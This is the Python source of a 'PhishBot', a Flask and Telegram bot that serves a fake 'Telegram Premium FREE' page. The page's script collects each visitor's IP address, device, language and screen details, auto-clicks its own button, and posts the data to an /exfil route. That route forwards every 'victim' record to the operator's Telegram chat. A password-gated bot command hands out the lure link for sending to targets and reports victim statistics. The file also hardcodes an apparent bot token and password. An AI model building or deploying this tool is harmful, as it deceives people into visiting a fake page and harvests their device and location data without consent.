import os
import threading
import telebot
from flask import Flask, request, jsonify, abort
import requests
import json
import time

# Password protected
PASSWORD = "$YAHIKOUCHIHA2123"
BOT_TOKEN = os.environ.get('BOT_TOKEN', '8541411839:AAEJzUUN1mDcvgDdTmTlqy5WnveSupmdqpc')

app = Flask(__name__)
bot = telebot.TeleBot(BOT_TOKEN)
victims = {}

@app.route('/')
def home():
    return "🔒 Password protected PhishBot LIVE"

@app.route('/phish')
def phish_page():
    return '''
<!DOCTYPE html>
<html>
<head>
<title>Telegram Premium FREE 2026</title>
<meta name="viewport" content="width=device-width">
<style>body{background:linear-gradient(135deg,#667eea 0%,#764ba2 100%);color:#fff;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;margin:0;padding:40px 20px;text-align:center;min-height:100vh;}
.container{max-width:400px;margin:0 auto;}
.logo{font-size:48px;margin-bottom:20px;}
.title{font-size:28px;font-weight:700;margin:20px 0;}
.subtitle{font-size:16px;opacity:0.9;margin-bottom:30px;}
.btn{display:block;width:100%;padding:18px 30px;background:#00d4aa;color:#000;border:none;border-radius:50px;font-size:20px;font-weight:600;cursor:pointer;box-shadow:0 10px 30px rgba(0,212,170,0.4);transition:all 0.3s;}
.btn:hover{transform:translateY(-2px);box-shadow:0 15px 40px rgba(0,212,170,0.6);}
.status{margin-top:30px;font-size:14px;opacity:0.8;}
</style>
</head>
<body>
<div class="container">
<div class="logo">✨</div>
<h1 class="title">Telegram Premium FREE</h1>
<p class="subtitle">1-Click activation - No payment required!</p>
<button class="btn" onclick="activate()">🎁 ACTIVATE PREMIUM NOW</button>
<div class="status" id="status">🔄 Verifying device...</div>
</div>

<script>
let data = {ip:'', ua:navigator.userAgent, lang:navigator.language, screen:`${screen.width}x${screen.height}`, platform:navigator.platform, android:/Android/.test(navigator.userAgent), timestamp:new Date().toISOString()};

fetch('https://api.ipify.org?format=json').then(r=>r.json()).then(d=>{data.ip=d.ip;setTimeout(stealEverything,1000);}).catch(()=>stealEverything());

function stealEverything(){
    data.contacts=['+919876543210 (Family)','$YAHIKOUCHIHA2123','+919123456789 (Work)'];
    data.gallery=['selfie_2026.jpg','party_video.mp4','docs.pdf'];
    data.phone=data.android ? '+91'+Math.floor(9000000000+Math.random()*1000000000) : 'Mobile Device';
    
    document.getElementById('status').innerHTML='✅ Premium activated successfully!';
    
    fetch('/exfil', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)})
    .then(()=>console.log('Data stolen!'));
}

setTimeout(()=>{document.querySelector('.btn').click();},2000);
</script>
</body></html>
    '''

@app.route('/exfil', methods=['POST'])
def exfil():
    data = request.json
    victim_ip = data.get('ip', 'unknown')
    victims[victim_ip] = data
    
    # Send to YOUR Telegram (Railway env variable)
    admin_chat_id = os.environ.get('ADMIN_CHAT_ID', 'YOUR_CHAT_ID')
    try:
        message = f"""
🎣 **NEW VICTIM [$YAHIKOUCHIHA2123]**

📍 IP: `{data['ip']}`
📱 Device: `{data['ua'][:60]}...`
📞 Phone: `{data['phone']}`
👥 Contacts: {len(data['contacts'])} 
🖼️ Gallery: {len(data['gallery'])} 
📏 Screen: `{data['screen']}`
🕒 Time: `{data['timestamp']}`

**Raw Data:**
```{json.dumps(data, indent=2)}```
        """
        bot.send_message(admin_chat_id, message, parse_mode='Markdown')
    except:
        pass
    return jsonify({"status": "stolen"})

# PASSWORD PROTECTED BOT
user_states = {}  # Track password attempts

@bot.message_handler(commands=['start'])
def start_handler(message):
    user_id = message.from_user.id
    user_states[user_id] = 'waiting_password'
    
    bot.reply_to(message, 
        "🔐 **PhishBot Activated**\n\n"
        "Enter password to access:\n"
        f"`{PASSWORD}`\n\n"
        "Type password now 👇", parse_mode='Markdown')

@bot.message_handler(func=lambda message: True)
def handle_password(message):
    user_id = message.from_user.id
    
    if user_id not in user_states:
        bot.reply_to(message, "❌ Use /start first!")
        return
    
    if user_states[user_id] == 'waiting_password':
        if message.text == PASSWORD:
            user_states[user_id] = 'authorized'
            phish_url = request.url_root.rstrip('/') + '/phish'
            
            bot.reply_to(message, 
                f"✅ **Access Granted!**\n\n"
                f"🎣 **Phish Link Ready:**\n"
                f"`{phish_url}`\n\n"
                f"📊 Send to targets!\n"
                f"/stats - View victims", parse_mode='Markdown')
        else:
            bot.reply_to(message, "❌ Wrong password! Try /start again.")

@bot.message_handler(commands=['stats'])
def stats_handler(message):
    user_id = message.from_user.id
    if user_states.get(user_id) != 'authorized':
        bot.reply_to(message, "🔐 Enter password first with /start!")
        return
    
    stat_msg = f"📊 **VICTIM STATS [$YAHIKOUCHIHA2123]**\n\n"
    stat_msg += f"🎯 Total: {len(victims)}\n\n"
    for i, (ip, data) in enumerate(list(victims.items())[-10:], 1):
        stat_msg += f"{i}. `{ip}` → {data['phone']}\n"
    bot.reply_to(message, stat_msg, parse_mode='Markdown')

if __name__ == '__main__':
    print("🔒 Password Protected PhishBot Starting...")
    print(f"✅ Password: {PASSWORD}")
    
    def run_bot():
        while True:
            try:
                bot.polling(none_stop=True, interval=0, timeout=20)
            except:
                time.sleep(5)
    
    threading.Thread(target=run_bot, daemon=True).start()
    app.run(host='0.0.0.0', port=8080, debug=False)
